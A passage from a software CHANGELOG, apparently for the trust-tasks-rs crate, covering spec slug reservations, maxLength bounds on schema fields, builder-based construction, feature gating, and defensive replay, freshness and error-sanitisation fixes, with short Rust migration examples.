- **rs**: Enforce both halves of the SPEC §6.1 slug reservation ([#293](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/293))

* fix(rs): enforce both halves of the SPEC 6.1 slug reservation

  TypeUri rejected a published framework specification and accepted a reserved
  one, in the same function pair:

    REJECTED  trust-task-control     published since 0.1; its Type URI would not parse
    PARSES    trust-ceremony-evil    reserved by 6.1, accepted from any party

  is_reserved_namespace checked only the trust-task half of
  ^trust-(task|ceremony)($|-|/), so the ceremony half of the reservation — which
  exists precisely so the ceremony layer has a namespace no other party can claim
  first — protected nothing. And is_allowed_framework_slug listed five slugs
  where specs/spec.meta.schema.json lists seven, so two published specs sat
  inside the reservation with no permission to be there.

  The allowlist is one of two hand-maintained copies. The new test reads the
  meta-schema's copy and fails naming the missing slug if they drift again;
  verified by removing trust-task-control and watching it fail.

  Found while retiring trust-task-ok ([#292](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/292)), which swept for references to the
  slug and noticed the two lists disagreed.



### Specifications

- Bound the remaining free-text payload members and state who reads them ([#301](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/301))

SPEC.md §7.3 (framework 0.5.0) item 19 has three parts. PR #296 closed most
  of part 1 for eight member names (`reason`, `note`, `detail`, `description`,
  `message`, `text`, `label`, `comment`), 92 members in all. Sweeping the whole
  corpus rather than a name list finds **48 more** unbounded free-text members
  across 27 draft specifications and 10 shared schemas, under names the earlier
  sweep did not look for: `purpose`, `deviceLabel`, `displayName`, `explanation`,
  `summary`, `title`, `name`, `blurb`, `filename`, `trace`, `error`, `lastError`,
  `deniedReason`, `displayHint`, `consequences`, `rpName`, `userName`,
  `userDisplayName`.

  The one the earlier review named specifically is here: `task-consent`'s
  `Effect.summary` — the member its own schema calls "the ONLY member a consent
  surface is guaranteed to be able to render" — was unbounded on the surface a
  human reads to approve an action. It is now 500, the same figure as the `note`
  beside it.

  Bounds are drawn from the vocabulary the corpus already uses and sized per
  member, not applied uniformly:

      64   WebAuthn entity names (`rp.name`, `user.name`, `user.displayName`,
           `rpName`, `userName`, `userDisplayName`) — the length WebAuthn tells
           authenticators to truncate to, so a longer value would be silently
           cut on the device rather than carried.
     128   `purpose` where it names a decision slot or a declared intent. This
           is consistency repair, not a new judgement: policy/activate/0.1 and
           policy/active/0.1 already declared `maxLength: 128` on the request
           member while the response that echoes it declared none.
     256   display labels and names — `deviceLabel`, `displayName`,
           `displayHint`, `label`, `title`, `name`, `blurb`, `filename`;
           matches #296's reasoning that a display name is not prose.
     500   consent-surface prose a human reads while deciding — `Effect.summary`,
           `consequences[]`, credential-exchange `purpose`, `deniedReason`;
           matches task-consent/request/0.1 `note`.
    1024   operator or service diagnostic prose — `explanation`, `trace[]`,
           `error`, `lastError`, and vta/credentials/issue `purpose`.

  **Part 3 of the MUST is the half nobody had done.** Item 19 also requires each
  specification to state who reads a free-text value, whether the recipient is
  expected to retain it, and whether it is trusted. Prose is added to the
  `## Security & Privacy` section of all **37** draft specifications that reach a
  newly bounded member — the 27 whose own payload schema moved, plus 10 that
  reach one through a shared `$def`. `vta/credentials/issue/0.{1,2}` had no such
  section at all and now carry one containing the item 19 statement; both remain
  on the Security & Privacy debt allowlist, because neither yet has the four
  sub-headings the repo lint wants. The other 35 sections were extended in place.

  Deliberately untouched, matching #296's own carve-outs:

    * `messaging/_shared/0.1` `AuditEntry.detail` and `did-management/_shared/0.1`
      `DomainEntry.label` — shared `$defs` reachable from a retired specification,
      so bounding them would move a frozen specification's wire contract. These
      are the only two shared schemas in this change's blast radius that a
      retired spec reaches; the ten this PR edits are draft-only.
    * Members item 19's own last paragraph excludes: identifiers, opaque handles,
      digests and references; and values carried verbatim from an external
      vocabulary — DNS domains, did:webvh agent-name local parts, DID logs, Rego
      source, RFC 6901 pointers, HTTP header and cookie names, APNs topics, IANA
      media types, BCP 47 language tags, and maintainer- or community-defined
      role and kind vocabularies.

  Two members were bounded where the schema's own description calls the value an
  undeclared closed set (`nature`, `wired` in vtc/ceremonies/list) — deliberately
  left alone, because the right fix there is the closed enumeration item 19
  prefers, not a length.

  All 48 members sit in `status: draft` specifications and are amended in place
  per SPEC §5.2. `npm run validate` re-checks all 533 fenced example documents
  against the amended schemas; none is rejected by a new bound.

  **Still open, and deliberately not in this PR:** item 19's "SHOULD be OPTIONAL"
  half. 18 of the 48 members bounded here are REQUIRED — `CredentialCreationOptions`
  `rp.name`/`user.name`/`user.displayName`, credential-exchange `purpose` (both
  copies), `Effect.summary`, `ContextRecord.name` and vta/contexts/create `name`,
  the three `enroll-challenge` WebAuthn names, `CommunityProfile.name`,
  `CommunityProfileView.name`, `CommunityProfileSnapshot.name`, and the four
  decision-slot `purpose` members. Added to the 13 #296 found, that is 31.
  Making any of them optional is a wire-compatibility change and belongs in its
  own PR; several (purpose binding, `Effect.summary`) are required by design and
  the specification should say so rather than change.

  This is **breaking**, on the same terms #296 judged itself so: typify emits a
  bounded member as a validating newtype, so `Option<String>` becomes
  `Option<PayloadDeviceLabel>`, `Option<PayloadDeniedReason>`,
  `Option<AttachmentRefFilename>` and so on, and the newtype rejects in
  `Deserialize` a document the library previously accepted. `@openvtc/trust-tasks`
  generates unchanged *types* — TypeScript has no length refinement — but its
  embedded schemas now reject over-long values at runtime. No version is bumped
  and no changelog is written: release-plz computes both from this title.

- Bound every free-text payload member with a maxLength (§7.3) ([#296](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/296))

* spec: bound every free-text payload member with a maxLength

  SPEC.md §7.3 (framework 0.5.0) requires that any member holding free
  text declare a `maxLength`. 92 free-text string members across 83 draft
  schemas carried none, leaving the wire contract unbounded and every
  consumer to invent its own ceiling — or none, which is what §10.3
  (schema-validation DoS) exists to prevent.

  Bounds are chosen per member from the vocabulary the registry already
  uses rather than applied uniformly:

    256   `label`, `comment` — a display name or an OpenSSH key comment;
          matches the existing 256 on provision/integration `label` and
          the `name` members alongside it.
    500   requester-authored prose that a surface renders to a human who
          is deciding something; matches task-consent/request/0.1 `note`,
          the registry's considered consent-surface bound.
    1024  `reason`, `description`, `message` — operator or service prose
          recorded for audit or returned as a diagnostic; matches the six
          existing `reason: 1024` and the `description: 1024` in policy/
          and vtc/endorsement-type.
    16384 chat/message `text` — the task's actual content rather than
          metadata about it; matches the corpus's long-form bound on
          vault `secureNotes`.

  All amended specifications are `status: draft`, so the change is made in
  place per SPEC §5.2. Deliberately untouched:

    * 17 members in `retired` specifications, frozen by SPEC §6.4.
    * messaging/_shared/0.1 `AuditEntry.detail` and did-management/
      _shared/0.1 `DomainEntry.label` — shared $defs reachable from a
      retired specification, so bounding them would change a frozen
      specification's effective wire contract.
    * vault/_shared/{0.1,0.2,0.3} `TspMessageEnvelope.message` — opaque
      base64url TSP bytes, not free text.

  The `label` description in vault/_shared/*/vault-entry.schema.json said
  the wire spec enforced no maximum length. It now does, so the sentence
  is corrected rather than left contradicting the schema it annotates.

  `npm run validate` re-checks all 533 fenced example documents against
  the amended schemas; none is rejected by a new bound.



**No version has been taken for this entry yet, deliberately.** The change below
is breaking under the rules at the top of this file, so releasing it moves the
leading component and drags the six dependent crates with it — the workspace
event the callout above says to plan rather than discover. Three specification
PRs are in flight against the same registry; whoever sequences that cascade
assigns the number and dates this heading.

### Changed

- **BREAKING.** 92 free-text payload members across 83 draft schemas now declare
  a `maxLength`, which SPEC.md §7.3 requires of any member holding free text.
  Two consequences, both observable by a consumer:

  1. **Type change.** A `String` member that gains a `maxLength` is generated by
     typify as a validating newtype, so `Option<String>` becomes
     `Option<PayloadReason>`, `Option<AclEntryLabel>`, and so on. Reads through
     `Deref` are unaffected; construction and assignment are not.
  2. **Behavioural change.** The newtype enforces its bound in `Deserialize`, so
     a document carrying an over-long value — one this library previously
     accepted — is now rejected. This is the "alters behaviour against an
     unchanged wire format" case named at the top of this file.

  #### Migration

  A builder setter takes the newtype rather than a `String`:

  ```rust
  // before
  let entry = grant::AclEntry::builder()
      .subject("did:web:carol.example")
      .role("moderator")
      .label("Carol — content moderation".to_string())
      .try_into()?;

  // after
  let entry = grant::AclEntry::builder()
      .subject("did:web:carol.example")
      .role("moderator")
      .label(grant::AclEntryLabel::try_from("Carol — content moderation")?)
      .try_into()?;
  ```

  The conversion is fallible precisely because the bound is real: a value longer
  than the schema permits now fails where it is authored rather than at the far
  end of the wire. Reading a member still derefs to `&String`, so
  `label.as_deref().map(String::as_str)` recovers an `Option<&str>`.

  Bounds were chosen per member from the vocabulary the registry already uses —
  256 for a display `label` or an OpenSSH key `comment`, 500 for requester
  prose a surface renders to a human deciding something (matching
  `task-consent/request/0.1` `note`), 1024 for `reason` / `description` /
  `message`, and 16384 for a `chat/message` `text` body. Members in `retired`
  specifications are untouched, frozen by SPEC §6.4.

## [0.14.0] - 2026-08-26

### Changed

- **BREAKING, and taken once so that no additive spec change is breaking
  again.** Every generated payload type is now `#[non_exhaustive]` and carries
  a builder. Cross-crate construction goes through the builder or
  `Default::default()` instead of a struct literal, and a `match` on a
  generated enum needs a wildcard arm.

  #### Migration

  A minimal `acl/grant` request was a struct literal naming thirteen members
  that carry no information — twelve `None`s and an empty `vec![]`:

  ```rust
  let payload = grant::Payload {
      entry: grant::AclEntry {
          subject: "did:web:alice.example".into(),
          role: "admin".into(),
          allowed_keys: None,
          scopes: vec![],
          label: None,
          created_at: None,
          created_by: None,
          updated_at: None,
          updated_by: None,
          expires_at: None,
          approve: None,
          step_up: None,
          ext: None,
      },
      reason: None,
      ext: None,
  };
  ```

  It is now the two members the specification actually requires:

  ```rust
  let entry: grant::AclEntry = grant::AclEntry::builder()
      .subject("did:web:alice.example")
      .role("admin")
      .try_into()?;
  let payload: grant::Payload = grant::Payload::builder()
      .entry(entry)
      .try_into()?;
  ```

  A struct whose members are all optional also has `Default`, so
  `list::v0_1::Payload::default()` replaces a literal of seven `None`s.

  **This is the last time an additive spec change breaks a construction site.**
  The tax this CHANGELOG has recorded repeatedly — "consumers constructing
  `AclEntry` with a struct literal must add `step_up: None`", "source-breaking
  for Rust consumers (the wire is unchanged)" — was the direct consequence of
  the generated structs being plain, exhaustive and builderless. A member added
  to a schema after this release lands in the builder as one more optional
  setter and leaves every existing call site compiling. The same now holds for
  a value added to a schema `enum`, on the precedent `StandardCode` set in
  0.7.0.

  Reading a payload is unchanged: the fields are still `pub`, so every
  `doc.payload.entry.role` keeps working. Only construction moved.

  The builder is typify's, not this crate's: `X::builder()` returns a
  `builder::X` with one setter per member, and `TryFrom<builder::X> for X`
  reports a missing required member as a `Result` rather than a panic. A setter
  takes anything that `TryInto`s the member's type, so `.role("admin")` works
  where the member is a `String` and `.label("…".to_string())` works where it
  is an `Option<String>`.

- **BREAKING: `HttpsClient::send` in `trust-tasks-https` takes one type
  parameter.** See that crate's CHANGELOG; the enabling change is here.

### Added

- **`RequestPayload`, pairing a request payload with its response type**
  (SPEC §4.4.1). The codegen emits
  `impl RequestPayload for Payload { type Response = Response; }` for every
  specification that defines a `$defs.Response`, so a transport can infer the
  response type instead of being told it — which is what removes the second
  type parameter from `HttpsClient::send` and, with it, the class of bug where
  `send::<grant::Payload, revoke::Response>(req)` compiled and failed against a
  live server.

  It is a **separate trait**, not an associated type on `Payload`, because
  associated type defaults are still unstable in Rust
  ([rust-lang/rust#29661](https://github.com/rust-lang/rust/issues/29661)): a
  required `type Response` on `Payload` would break every hand-written
  `Payload` impl, including this crate's own hand-modelled `trust-task-error`
  payload. Implementing `Payload` is exactly as cheap as it was.

  A specification defining no `$defs.Response` gets **no** `RequestPayload`
  impl. There is no response document to name, and the absence says so rather
  than a stand-in doing it badly — `()` is not a `Payload` and would let
  `send()` compile for an exchange that returns no document, and
  `trust_task_ok::v0_1::Payload` is being retired by framework 0.5.0 in favour
  of a specification declaring an empty `#response` of its own. When a
  specification adopts that empty `#response`, the codegen sees the
  `$defs.Response`, emits the type, and emits the impl — no change needed here.

### Notes

- **`ext` still deserialises as `Option<Ext>`.** Mapping it to
  `#[serde(default)] ext: Ext` so it never has to be spelled was considered and
  rejected: `Ext` carries `minProperties: 1` in the framework schema, so an
  empty `Ext` would serialise as `{}` and fail validation where the member is
  today simply absent. Changing the wire is not on the table for an ergonomics
  release, and the builder removes the need anyway — an unset `ext` is never
  spelled.

## [0.13.4] - 2026-08-26

### Added

- **One Cargo feature per top-level spec family, so a consumer can compile the
  three tasks it uses instead of all 344.** `specs/` is 15 MB of generated
  types and every consumer paid for the whole registry; the largest consumer in
  the ecosystem keeps 172 hand-maintained URI string constants rather than
  depend on these types at all, and compile weight is part of why.

  Each of the 26 non-framework families — `acl`, `audit`, `auth`, `chat`,
  `config`, `confirm`, `consent`, `credential-exchange`, `device`,
  `did-management`, `git-trust`, `governance`, `keys`, `messaging`, `policy`,
  `provision`, `push`, `registry`, `sync`, `task-consent`, `vault`, `vrc`,
  `vta`, `vtc`, `webvh`, `witness` — now has a feature of the same name, and
  `all-specs` enables all of them.

  Measured on one machine, dependencies cached, `CARGO_INCREMENTAL=0`,
  `cargo clean -p trust-tasks-rs` before each run:

  | selection | before | after |
  |---|---|---|
  | default features | 21.7 s | 22.4 s |
  | `--features validate` | 21.3 s | 22.2 s |
  | `--no-default-features --features vault` | n/a | **4.0 s** |
  | `--no-default-features --features vault,validate` | n/a | **4.0 s** |
  | `--no-default-features --features acl` | n/a | **1.2 s** |

  The default column is deliberately flat: it compiles the same 344 modules it
  always did, and the difference between the two figures is run-to-run
  variance. The saving is entirely in what a consumer can now decline. The
  generated tree is still 15 MB on disk — this changes what is compiled, not
  what ships.

  ("before" was measured at `cd170a1`, i.e. 0.13.2; 0.13.3 added hand-written
  code only and does not move the generated tree.)

  The feature table and the `#[cfg]` gates are written by
  `trust-tasks-codegen` from what is on disk under `specs/`, and
  `tests/spec_feature_manifest.rs` re-derives the family set from `specs/`
  and fails if the two disagree. `CLAUDE.md` documents three separate
  incidents of a hand-maintained list drifting from the tree; this list is
  not one of them.

  The five framework-reserved families of SPEC §6.1
  (`trust-task-control`, `trust-task-discovery`, `trust-task-next-step`,
  `trust-task-ok`, `trust-ceremony-receipt`) are **not** gated. The crate's own
  framework machinery depends on them unconditionally — `discovery.rs` does
  `use crate::specs::trust_task_discovery::v0_1` at module scope — and they are
  1.4% of the generated tree, so gating them would cost every consumer the
  framework surface and save nothing.

### Changed

- `schema_index::schema_for` returns `None` for a Type URI whose family was not
  selected. That is the documented meaning of `None` ("this build knows no spec
  for it") and is unreachable under `default`, which enables every family.

> **Non-breaking under `default`, with one caveat.** `default = ["all-specs"]`,
> so a consumer who configures nothing compiles exactly the module tree it
> compiled in 0.13.3. The exception is a consumer that already wrote
> `default-features = false` — a no-op against 0.13.3's empty `default`, but
> from 0.13.4 it deselects every family. Such a consumer adds `"all-specs"`
> (or the families it uses) to `features`.

## [0.13.3] - 2026-08-26

### Added

- **`AsyncDispatcher<Ctx, R>` — async, context-carrying dispatch.**
  `Dispatcher::on` takes `Fn(TrustTask<P>) -> R`: synchronous, with nowhere to
  put request-scoped state. A handler that must `await` a database, a DID
  resolution or an approval prompt cannot be written against it, so every
  receiver in the wild hand-rolls its own router instead — and none of them
  answer `unsupportedVersion` for a known slug at an unknown `MAJOR.MINOR`
  (SPEC §5.2 / §8.3); they answer `unsupportedType`, telling a producer its spec
  is unimplemented when the real fix is to downgrade.

  `AsyncDispatcher` is the async sibling: `.on_async::<P, _, _>(|req, ctx| async
  move { … })`, `.dispatch(doc, ctx).await`, `.dispatch_or_reject(doc, ctx,
  error_id).await`. It keeps the routing table `Dispatcher` already had, so the
  `unsupportedType` / `unsupportedVersion` split falls out by construction, and
  it downcasts `Value → P` once per message rather than once per arm.

  After the downcast — the first point at which the codegen-emitted `Payload`
  flags are reachable — it applies `TrustTask::enforce_spec_policy` to request
  documents, covering §7.2 items 5b (`recipient` REQUIRED), 7A (`proof`
  REQUIRED) and 8 (audience binding). That is the same method `consume_inbound`
  and the HTTPS server call, so the three cannot drift. `#response`-variant
  documents route straight through, since those items govern what a consumer
  demands of a request.

  `Dispatcher` is untouched and remains the right tool for a synchronous match.

## [0.13.2] - 2026-08-26

### Changed

- **Regenerated after the registry re-cased 28 references to the §8.3 *standard*
  error codes** (SPEC §4.10 rule 2). Where 0.13.1 covered rule 4's SHOULD over a
  specification's own extended codes, this covers rule 2's MUST over the
  framework's own — `permission_denied` where §8.3 says `permissionDenied`.

  Only one spec's schema named a standard code in a `description`
  (`trust-task-discovery/0.1`, `requiredExt`), so the movement is confined to
  the doc comments and the embedded `PAYLOAD_SCHEMA` literal of
  `specs::trust_task_discovery::v0_1`. Descriptions do not participate in
  validation: no generated type, constant or behaviour changes, so this is a
  patch.

  `trust-task-error/0.1` was deliberately **not** re-cased and no generated
  module moved on its account. Its snake_case table is the published
  framework-0.1 error vocabulary, `trust-task-error/0.2` exists solely to carry
  the re-cased set and declares `wireCompatibleWith: "0.1"`, and the Rust side
  of that slug is hand-modelled in `error.rs` rather than generated.

## [0.13.1] - 2026-08-26

### Changed

- **Regenerated after the registry re-cased 200 extended error codes to
  lowerCamelCase** (SPEC §4.10 rule 4). The only movement is `description` text
  inside embedded `PAYLOAD_SCHEMA` literals, where 21 schemas referenced a code
  by name. Descriptions do not participate in validation, so no generated type,
  constant or behaviour changes — this is a patch.

  The rename itself is wire-visible for *services*: an emitter sending the old
  spelling no longer matches what the registry declares. That migration is
  documented on the pull request, not here, because it does not reach this
  library's API.

## [0.13.0] - 2026-08-26

### Changed

- **`vta/memory/list/0.1` now requires a `proof` on its response.** Correcting
  that task's `exposure.discloses` from `metadata` to `secret` — its response
  returns every free-text memory `value` in a context — engages the registry's
  proof floor, which obliges a secret-disclosing response to be attributable.
  The generated `Response` impl's `IS_PROOF_REQUIRED` therefore flips to `true`,
  and a consumer now rejects an unproofed response it previously accepted.

  Behaviour changed against an unchanged wire format, which under the rules at
  the top of this file the library version has to say so. Ten other `exposure`
  corrections in the same change move no constant.

- **`trust-task-discovery/0.1` bounds `patterns` at 16 items** and raises its
  proof requirement to RECOMMENDED. Neither moves a generated constant
  (`IS_PROOF_REQUIRED` flips only on REQUIRED); the schema bound is reflected in
  the regenerated modules.

## [0.12.1] - 2026-08-26

### Added

- **`keys/create/0.1` gains `keyId`.**

  0.11.17 added `internal`, and an internal key exposed the gap: it derives
  from no seed, so it has no `derivationPath` for the maintainer to name it
  after, and the request had no other way to name it. A maintainer offering
  internal keys therefore had to invent an identifier or refuse every request
  — and that identifier is the consumer's handle for every later
  `keys/{show,sign,rename,revoke}` call, so inventing one is a poor answer.

  Optional, because for an ordinary derived key a maintainer MAY default it to
  `derivationPath`, which is what implementations already do. The specification
  says a maintainer MUST reject a colliding `keyId` rather than overwrite,
  since silently replacing a signing key is the worst available outcome.

## [0.12.0] - 2026-08-26

> ### ⚠ Breaking, and released as a workspace event
>
> Under the rules at the top of this file this change earns **`0.12.0`**: it
> adds a required argument to `consume_inbound`, adds variants to two public
> enums, and — most importantly — makes a consumer reject documents it used to
> accept. Moving the leading component is a workspace event, so this release
> also carries the six crates that depend on this one: each has had its
> `trust-tasks-rs` requirement moved to `version = "0.12"` and its own leading
> component bumped. Publish in the dependency order `publish.yml` uses.

### Added

- **`ReplayGuard` — the duplicate-execution record of SPEC §7.2 item 11.**

  Item 11 is normative and unconditional for a *consequential Trust Task*: a
  document already accepted under a given `id` **MUST NOT** cause the effect a
  second time, and a *different* document under the same `id` **MUST** be
  rejected with `idConflict`. §8.4 is the same rule seen from the producer's
  end — a retry is a bit-for-bit resend, and it is safe *precisely because*
  item 11 obliges the consumer to absorb it. §10.1 names it as the defence
  against replay by the original recipient.

  No runtime implemented it. Every transport binding delegates it: `https/0.2`
  §5 says "Freshness / replay: None", and `didcomm/0.2` §6, `didcomm-v1/0.2` §6
  and `tsp/0.1` §7 say the same. There was no id-keyed store anywhere, and
  `StandardCode::IdConflict` was emitted by nothing. A captured envelope or a
  bearer-authenticated body, re-sent, executed `acl/grant` or `vault/release`
  again — and an ordinary mediator retry did it by accident.

  The seam is an object-safe async trait so a replicated deployment can back it
  with a shared store; `InMemoryReplayGuard` is the batteries-included LRU
  default and is documented as **not** correct behind a load balancer.

  The record is keyed on the document `id` — which §7.2 requires, to the
  exclusion of transport message ids and execution handles — and holds a
  SHA-256 digest of the canonical serialization of the whole document. Not the
  received octets: a re-indented body, or a member order chosen by an
  intermediary, would make a legitimate retry look like a different document,
  and the consumer would answer it with `idConflict` or execute it. The digest
  covers `proof`, which is a deliberate difference from the §4.9.3 *task
  digest* over `document ∖ proof`; §4.9.3 spells the distinction out, and §8.4
  requires a re-signed `proof` over identical content to be `idConflict` rather
  than an absorbed retry.

- **`FreshnessPolicy` — the acceptance window of SPEC §4.2 / §7.2 item 4.**

  `validate_basic` checked `expiresAt` and nothing else; `issuedAt` was parsed
  and looked at by nobody. So a document stamped a year in the future was
  accepted — and accepted again for the whole of that year — and one whose
  `expiresAt` sat at or before its own `issuedAt` was accepted whenever the
  clock happened to sit before the expiry.

  It is also what makes item 11 implementable. §7.2 (*Bounding the record*)
  makes the acceptance window and the replay record's retention **the same
  bound**; without a window the record would have to be kept forever, and a
  document the consumer can place in no window at all is one §7.2 forbids
  executing a consequential task on. `consume_inbound` refuses that case rather
  than pretending to guard it.

- `TrustTask::validate_freshness`, `ConsumeChecks`, `ReplayPolicy`,
  `document_digest`, `DocumentDigest`, `ReplayVerdict`, `ReplayGuardError`,
  `canonical_json`, `sha256_hex`, and `RejectReason::malformed_from_serde`.
- `trust_task_error_type_uri()` is now `pub` — the single source of truth for
  the emitted `trust-task-error` version, as `CLAUDE.md` already assumed it
  was. Three answers were in circulation (`0.5` here and in the TS runtime,
  `0.2` in the HTTPS server, `0.1` in the READMEs).
- Wire-message constants: `PROOF_INVALID_WIRE_MESSAGE`,
  `IDENTITY_MISMATCH_WIRE_MESSAGE`, `WRONG_RECIPIENT_WIRE_MESSAGE`,
  `STALE_WIRE_MESSAGE`, `UNAVAILABLE_WIRE_MESSAGE`.

### Changed — behavioural

- **`consume_inbound` takes a fourth argument, `ConsumeChecks`.** Required, not
  defaulted, for the reason `PayloadPolicy` is: whether the task a consumer
  implements is *consequential* is a decision only that consumer can make, and
  the failure mode of getting it wrong silently is an ACL grant applied twice
  by a mediator retry. Use `ConsumeChecks::consequential(&guard)` or
  `ConsumeChecks::not_consequential()`.

- **`consume_inbound` now enforces freshness.** Under any policy it rejects an
  `issuedAt` beyond the skew tolerance (`malformedRequest`) and an `expiresAt`
  at or before `issuedAt` (`malformedRequest`). Neither is emitted by a
  conforming producer, but a deployment whose producers are not conforming will
  see documents refused that previously passed.

- **`ConsumeOutcome` gains `Duplicate { prior_response, in_flight }`.** It is
  **not** an error: §7.2 (*Disposition of a duplicate*) — "In no case is a
  duplicate reported as `taskFailed`; the task did not fail, it already
  happened." Callers matching exhaustively must handle it.

- **`RejectReason` gains `IdConflict` and `Stale`.** Callers matching
  exhaustively must add arms. `RejectReason::code()` maps `Stale` to `expired`:
  §8.3 defines no separate code, and the window is the consumer's own bound on
  when it is still willing to act.

- **`consume_inbound` requires `R: Serialize`**, so a completed execution's
  response can be retained for the duplicate that follows it.

### Fixed — security

- **`proofInvalid` no longer carries verifier internals on the wire.**
  `wire_message` sanitised only `IdentityMismatch` and `WrongRecipient`, so
  `ProofInvalid { reason }` passed the verifier's own text through — strings
  such as `resolve did:web:x: <error>`, `verificationMethod … not present in DID
  document`, and `verificationMethod is controlled by {vm_did}, not the
  document issuer {issuer}`. The recipient of that message is by construction
  *unauthenticated* — the proof did not verify — so it was a
  resolver-reachability and DID-document oracle, answered at the sender's
  chosen rate. SPEC §12.4 makes the rule explicit for `identityMismatch` and
  generalises it to every code. The detail remains on the `Display` impl, which
  is what the operator logs.

  `Unavailable` and `Stale` are sanitised on the same reasoning: the first
  would otherwise name a backing store, the second the size of the consumer's
  acceptance window.

- **`RejectReason::malformed_from_serde` categorises deserializer failures**
  instead of echoing `serde_json`'s member path and byte offset, which describe
  the consumer's internal type layout to anyone willing to send malformed JSON.

### Documentation

- README: the `consume_inbound` example took 7 arguments and the function took
  8 (`payload_policy` was added later); it now takes 9 and compiles. The
  `trust-task-error/0.1` claims and the "`0.1.0` — tracks `SPEC.md` version
  `0.1`" status line were both years stale.

### Not in this release

The binding crates still do not apply either check to the documents they
consume themselves — see the PR body. They are owned by concurrent work and
were deliberately left untouched.

## [0.11.17] - 2026-08-26

### Added

- **`keys/create/0.1` gains `internal`, and `KeyOrigin` gains `internal`.**

  A maintainer may hold keys that are generated from a CSPRNG rather than
  derived from a seed — reproducible from nothing, recoverable by no means once
  the maintainer's storage is gone. The value of such a key is precisely that
  it cannot be exported. Neither the request nor the response vocabulary could
  express it: `keys/create` is `additionalProperties: false`, so a consumer
  asking for one was rejected outright, and `KeyOrigin` offered only `derived`
  and `imported`, so a maintainer that minted one could not describe it.

  The response side matters more than it looks. A consumer asks for an
  unexportable key because it needs that property; a maintainer that ignored an
  unrecognised member and returned a derived key would hand back something that
  looks identical and is not. `origin` is `internal` iff the request was
  honoured, which makes the difference detectable rather than a matter of
  trust — and the specification now says a maintainer that cannot mint one MUST
  reject rather than silently downgrade.

  `derivationPath` and `internal: true` are documented as contradictory: an
  internal key derives from no seed and records no path.

  `internal` declares no JSON Schema `default`, for the reason 0.11.16 records
  for `VaultEntry.status`: a declared default is materialised by the generated
  bindings, so an absent member reappears as an explicit `false` and breaks
  round-trip idempotence. `keys/create`'s own request example caught it.

  Additive: both members are optional, and `KeyOrigin` gains a value rather
  than changing one, so no previously-valid document becomes invalid.

## [0.11.16] - 2026-08-26

### Added

- **`vault/_shared/0.1/vault-entry`'s `VaultEntry` gains `status`,
  `archivedAt`, `deletedAt` and `graceUntil`.**

  `vault/list/0.1` already specifies a `status` request filter whose `all`
  value "lists every entry regardless of lifecycle state". That view was not
  usable: `VaultEntry` is `additionalProperties: false` and carried no
  lifecycle member, so a consumer that asked for every state received a mixed
  list it had no way to partition. A specification that offers a filter and
  then withholds the member the filter selects on is inconsistent with itself,
  in the same way `CredentialCreationOptions` without `extensions` was in
  0.11.15.

  `graceUntil` is the member that matters most in practice. A `deleted` entry
  is a tombstone, not an absence, and without a deadline a consumer cannot
  distinguish "still restorable" from "gone" — which is the difference between
  a holder recovering their credential and losing it.

  All four are optional, and an absent `status` means `active`, so a maintainer
  that models no archival lifecycle omits them and every existing document
  stays valid. Additive: five specifications that reference the shared
  component (`vault/{get,list,sync,upsert}` and `sync/event`) pick the members
  up, and no previously-valid document becomes invalid.

  `status` deliberately declares no JSON Schema `default`. A declared default
  is materialised by the generated bindings, so an absent `status` would
  reappear as an explicit `"active"` on re-serialisation — which broke
  round-trip idempotence for `vault/list`'s own response example on the first
  attempt at this change.

## [0.11.15] - 2026-08-26

### Added

- **`auth/_shared/0.1/webauthn`'s `CredentialCreationOptions` and
  `CredentialRequestOptions` gain `extensions`.**

  Both components state that they mirror the WebAuthn Level 2
  `PublicKeyCredentialCreationOptions` / `PublicKeyCredentialRequestOptions`
  dictionaries. Those dictionaries define `extensions`; these did not, while
  also being `additionalProperties: false` — so the two claims contradicted
  each other, and **a server emitting standard WebAuthn options could not
  conform**. The widely-used server libraries emit the member by default, so
  the practical effect was that conforming required stripping a standard field
  on the way out.

  Structure is deliberately unconstrained. The set of extensions is open and
  registered outside this framework; enumerating them here would date the
  schema against a registry it does not own, and a closed list would reproduce
  the original defect one revision later.

  Additive, so a patch bump. Affects `auth/passkey/enroll/start/{0.1,0.2}`,
  `auth/passkey/login/start/0.2` and `auth/passkey/revoke/start/0.1`, which
  all reference these components.

## [0.11.14] - 2026-08-26

### Added

- **`vtc/relationships/graph/0.2`** — an edge is a **pair**, not a credential.

  `0.1` called each credential an edge, which made a DTG edge inexpressible:
  the two directed halves between the same pair of identifiers are one
  relationship, and a flat list left every consumer to re-derive that — sort
  the DIDs, group by pair, decide for itself what "complete" means. Two
  implementations doing that independently disagree at the margins, which is
  the reasoning a schema exists to settle once.

  `endpoints` carries the two DIDs sorted, `halves` every credential between
  them, and `complete` whether both parties have asserted. An edge asserted by
  one party is a claim; an edge asserted by both is a relationship, and only
  the model can say which. `GraphHalf.personaDid` makes deliberate correlation
  readable: two pairwise halves carrying the same persona are the same party,
  said so by that party.

- **`vtc/relationships/list/0.2`** — `vrcSha256` becomes
  `vrcDigestMultibase`.

  A bare hex digest names neither its hash function nor its encoding, so two
  parties comparing one must agree on both out of band — and the member name
  was the only record of the function, which stops being true the moment
  anything but SHA-256 is wanted. `relationships/publish/0.2` already takes a
  multibase digest on the way in; `0.1` read back a different encoding from
  the one its sibling accepts.

### Changed

- **`vtc/relationships/graph/0.1`** and **`list/0.1`** are now `retired`,
  declaring `supersededBy` their `0.2`.

  Both breaking, both `draft`, so released as MINOR increments under
  SPEC §5.2.

## [0.11.13] - 2026-08-25

### Added

- **`schema_index::schema_for` now indexes response schemas**, under the same
  Type URI suffixed `#response` — 332 of them.

  The index answered only for requests, so a consumer could validate what it
  *received* and not what it *sent back*. A producer's own output is the half
  it can actually fix, and leaving it unindexed meant every implementation
  that wanted to check its emissions had to hand-write a match arm per task —
  which this function's own documentation already identifies as "validate
  whatever somebody remembered, which is not validation".

  `#response` is not a convention invented for the index: it is what each
  generated `Response` type already declares as its `TYPE_URI`. A task with no
  response side has no `#response` entry, and `None` remains a real answer.

## [0.11.12] - 2026-08-25

### Added

- **`vtc/auth/recognise/0.2`** — takes a holder-signed Verifiable Presentation
  instead of a bare `{vec, vmc}` credential pair.

  `0.1`'s payload was a **replayable impersonation token**. Both credentials
  are bearer artifacts, so anyone who obtained the pair — a relayed join, an
  audit log, a backup, a compromised device — held everything the payload
  required, and the recognising community could not tell the subject from
  someone holding a copy. No proof of key possession, no freshness, no
  audience binding, so one captured pair worked at every community that
